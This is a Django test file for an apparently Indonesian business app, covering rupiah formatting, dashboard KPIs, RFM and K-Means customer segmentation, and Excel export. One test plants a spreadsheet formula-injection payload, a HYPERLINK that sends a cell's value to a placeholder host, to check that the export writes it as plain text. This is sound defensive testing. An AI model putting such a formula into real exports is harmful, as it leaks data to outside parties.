from datetime import date, timedelta
from decimal import Decimal

from django.contrib.auth import get_user_model
from django.test import TestCase
from django.urls import reverse

from apps.core.models import Company, Membership, Role
from apps.inventory import services as stock
from apps.master.models import Customer, Product, Warehouse
from apps.sales import services as sales
from apps.sales.models import SalesInvoice, SalesInvoiceLine

from . import kpis
from .templatetags.rupiah import pct, rp_short

User = get_user_model()
D = Decimal


class FormatTests(TestCase):
    def test_rp_short(self):
        self.assertEqual(rp_short(D("412500000")), "Rp 412,5 jt")
        self.assertEqual(rp_short(D("41700000")), "Rp 41,7 jt")
        self.assertEqual(rp_short(D("2000000")), "Rp 2 jt")
        self.assertEqual(rp_short(D("1250000000")), "Rp 1,3 M")
        self.assertEqual(rp_short(D("950")), "Rp 950")
        self.assertEqual(pct(D("28.66")), "28,7%")


class PeriodTests(TestCase):
    def test_this_month_compares_same_days_last_month(self):
        p = kpis.resolve_period("bulan-ini", date(2026, 12, 17))
        self.assertEqual((p.start, p.end), (date(2026, 12, 1), date(2026, 12, 17)))
        self.assertEqual((p.prev_start, p.prev_end), (date(2026, 11, 1), date(2026, 11, 17)))

    def test_last_month_and_quarter(self):
        p = kpis.resolve_period("bulan-lalu", date(2026, 3, 31))
        self.assertEqual((p.start, p.end, p.prev_start, p.prev_end),
                         (date(2026, 2, 1), date(2026, 2, 28), date(2026, 1, 1), date(2026, 1, 31)))
        q = kpis.resolve_period("kuartal", date(2026, 12, 17))
        self.assertEqual((q.start, q.end, q.prev_start), (date(2026, 10, 1), date(2026, 12, 31), date(2026, 7, 1)))

    def test_short_month_end_is_clamped(self):
        p = kpis.resolve_period("bulan-ini", date(2026, 3, 31))
        self.assertEqual(p.prev_end, date(2026, 2, 28))

    def test_unknown_key_falls_back(self):
        self.assertEqual(kpis.resolve_period("x", date(2026, 12, 17)).key, "bulan-ini")


class DashboardTests(TestCase):
    def setUp(self):
        self.today = date(2026, 12, 17)
        self.company = Company.objects.create(name="Toko A")
        self.user = User.objects.create_user("mgr", password="x")
        Membership.objects.create(user=self.user, company=self.company, role=Role.MANAGER)
        self.wh = Warehouse.objects.create(company=self.company, code="U", name="Utama")
        self.cust = Customer.objects.create(company=self.company, code="C1", name="Budi")
        self.kaos = Product.objects.create(company=self.company, sku="K", name="Kaos", sell_price=100000,
                                           min_stock=8)
        self.topi = Product.objects.create(company=self.company, sku="T", name="Topi", min_stock=3)
        stock.opening_stock(self.company, self.user, product=self.kaos, warehouse=self.wh, qty=20, unit_cost=60000,
                            date=date(2026, 10, 1))

    def sell(self, d, qty, due=None):
        inv = SalesInvoice.objects.create(company=self.company, date=d, due_date=due or d, customer=self.cust,
                                          warehouse=self.wh)
        SalesInvoiceLine.objects.create(invoice=inv, product=self.kaos, qty=qty, unit_price=100000)
        return sales.post_invoice(inv, self.user)

    def test_kpis(self):
        self.sell(date(2026, 11, 10), 2, due=date(2026, 11, 10))   # lewat 37 hari, belum dibayar
        self.sell(date(2026, 12, 5), 3)
        sales.receive_payment(self.sell(date(2026, 12, 10), 1), self.user, amount=100000, date=self.today,
                              method="1102")
        data = kpis.dashboard(self.company, kpis.resolve_period("bulan-ini", self.today), self.today)
        self.assertEqual(data["revenue"], D("400000"))
        self.assertEqual(data["revenue_growth"], D("100"))
        self.assertEqual(data["gross_profit"], D("160000"))
        self.assertEqual(data["margin"], D("40"))
        self.assertEqual(data["overdue_total"], D("200000"))
        self.assertEqual(data["overdue_count"], 1)
        # Kaos sisa 14 (> 8), Topi 0 (<= 3) -> satu produk kritis.
        self.assertEqual(data["critical_count"], 1)
        self.assertEqual(data["critical_rows"][0].name, "Topi")
        self.assertEqual(len(data["weekly"]), 12)
        self.assertEqual(sum(w["value"] for w in data["weekly"]), D("600000"))
        self.assertEqual(data["top_products"][0]["amount"], D("400000"))

    def test_drafts_are_ignored(self):
        SalesInvoice.objects.create(company=self.company, date=self.today, due_date=self.today, customer=self.cust,
                                    warehouse=self.wh, total=999)
        self.assertFalse(kpis.has_sales(self.company))

    def test_home_shows_onboarding_then_dashboard(self):
        self.client.force_login(self.user)
        resp = self.client.get(reverse("core:home"))
        self.assertContains(resp, "Langkah awal")
        self.assertContains(resp, "2 dari 3 selesai")
        self.sell(self.today - timedelta(days=1), 1)
        for periode in ("", "bulan-lalu", "kuartal"):
            resp = self.client.get(reverse("core:home"), {"periode": periode})
            self.assertContains(resp, "Omzet mingguan")
        resp = self.client.get(reverse("core:home"), {"periode": "kuartal"}, headers={"HX-Request": "true"})
        self.assertNotContains(resp, "<html")
        self.assertContains(resp, "Omzet kuartal ini")

    def test_bar_chart_geometry(self):
        chart = kpis.bar_chart([{"week": self.today, "value": D("0")}, {"week": self.today, "value": D("75")}])
        self.assertEqual(chart["bars"][0]["d"], "")
        self.assertEqual([t["value"] for t in chart["ticks"]], [0, 20, 40, 60, 80])
        self.assertGreaterEqual(chart["bars"][1]["y"], chart["top"])


class SegmentationTests(TestCase):
    """Data buatan dengan empat pola pelanggan yang jelas berbeda."""

    def setUp(self):
        import random

        from django.utils import timezone

        self.today = timezone.localdate()
        self.company = Company.objects.create(name="Toko S")
        self.user = User.objects.create_user("fin", password="x")
        Membership.objects.create(user=self.user, company=self.company, role=Role.FINANCE)
        wh = Warehouse.objects.create(company=self.company, code="U", name="Utama")
        rng = random.Random(7)
        # (jumlah pelanggan, jumlah faktur, rentang hari lalu, nilai per faktur)
        patterns = {"setia": (8, 12, (2, 170), 900000), "potensial": (12, 3, (5, 120), 300000),
                    "berisiko": (10, 4, (110, 180), 400000), "baru": (8, 1, (1, 15), 150000)}
        self.expected = {}
        n = 0
        for name, (count, invoices, (lo, hi), value) in patterns.items():
            for _ in range(count):
                n += 1
                cust = Customer.objects.create(company=self.company, code=f"C{n}", name=f"{name} {n}")
                self.expected[cust.pk] = name
                for _ in range(invoices):
                    d = self.today - timedelta(days=rng.randint(lo, hi))
                    SalesInvoice.objects.create(company=self.company, date=d, due_date=d, customer=cust,
                                                warehouse=wh, status=SalesInvoice.Status.PAID,
                                                total=value * rng.uniform(0.8, 1.2))

    def test_segments_match_planted_patterns(self):
        from . import segmentation as seg

        result = seg.segment(seg.rfm_table(self.company, self.today))
        got = dict(zip(result.table["customer_id"], result.table["segment"]))
        agree = sum(got[c] == name for c, name in self.expected.items()) / len(self.expected)
        self.assertGreaterEqual(agree, 0.9)
        self.assertEqual([s["key"] for s in result.summary["segments"]], ["setia", "potensial", "berisiko", "baru"])
        self.assertAlmostEqual(sum(s["share"] for s in result.summary["segments"]), 100, delta=0.5)
        self.assertTrue(seg.insights(result.summary))

    def test_run_view_export_and_dashboard(self):
        from .models import AnalysisRun

        self.client.force_login(self.user)
        resp = self.client.post(reverse("analytics:run_segmentation"), {"months": "12"})
        self.assertRedirects(resp, reverse("analytics:segmentation"))
        run = AnalysisRun.objects.get()
        self.assertEqual(run.status, AnalysisRun.Status.DONE, run.error)
        self.assertEqual(run.segments.count(), 38)
        page = self.client.get(reverse("analytics:segmentation"), {"segmen": "setia"})
        self.assertContains(page, "38 pelanggan terbagi menjadi 4 segmen")
        xlsx = self.client.get(reverse("analytics:export_segments", args=[run.pk]), {"segmen": "baru"})
        self.assertEqual(xlsx["Content-Type"].split(";")[0],
                         "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")
        from io import BytesIO

        from openpyxl import load_workbook
        ws = load_workbook(BytesIO(xlsx.content)).active
        self.assertEqual(ws.max_row - 1, sum(1 for v in run.segments.values_list("segment", flat=True) if v == "baru"))
        self.assertContains(self.client.get(reverse("core:home")), "Dari analisis RFM + K-Means terakhir")

    def test_export_writes_formula_like_names_as_text(self):
        """Nama pelanggan berawalan "=" tidak boleh menjadi formula aktif di Excel."""
        from io import BytesIO

        from openpyxl import load_workbook

        from .models import AnalysisRun

        self.client.force_login(self.user)
        self.client.post(reverse("analytics:run_segmentation"), {"months": "12"})
        run = AnalysisRun.objects.get()
        customer = run.segments.filter(segment="baru").first().customer
        customer.name = '=HYPERLINK("http://contoh.invalid/?d="&C2,"Klik")'
        customer.save()

        xlsx = self.client.get(reverse("analytics:export_segments", args=[run.pk]), {"segmen": "baru"})
        ws = load_workbook(BytesIO(xlsx.content)).active
        names = [row[1] for row in ws.iter_rows(min_row=2)]
        dangerous = next(c for c in names if c.value == customer.name)
        self.assertEqual(dangerous.data_type, "s")

    def test_not_enough_data_gives_friendly_error(self):
        from .models import AnalysisRun

        other = Company.objects.create(name="Kosong")
        Membership.objects.create(user=self.user, company=other, role=Role.OWNER)
        self.client.force_login(self.user)
        self.client.post(reverse("core:switch_company", args=[other.pk]))
        resp = self.client.post(reverse("analytics:run_segmentation"), follow=True)
        self.assertContains(resp, "Butuh minimal 20 pelanggan")
        self.assertEqual(AnalysisRun.objects.get(company=other).status, AnalysisRun.Status.FAILED)

    def test_admin_role_cannot_open_analytics(self):
        admin = User.objects.create_user("adm", password="x")
        Membership.objects.create(user=admin, company=self.company, role=Role.ADMIN)
        self.client.force_login(admin)
        self.assertEqual(self.client.get(reverse("analytics:segmentation")).status_code, 403)

    def test_status_poll_refreshes_when_finished(self):
        from .models import AnalysisRun

        self.client.force_login(self.user)
        run = AnalysisRun.objects.create(company=self.company, kind=AnalysisRun.Kind.SEGMENTATION,
                                         status=AnalysisRun.Status.RUNNING, step=2)
        resp = self.client.get(reverse("analytics:segmentation"), {"status": "1"}, headers={"HX-Request": "true"})
        self.assertContains(resp, "langkah 2 dari 3")
        run.status = AnalysisRun.Status.DONE
        run.save()
        resp = self.client.get(reverse("analytics:segmentation"), {"status": "1"}, headers={"HX-Request": "true"})
        self.assertEqual(resp["HX-Refresh"], "true")
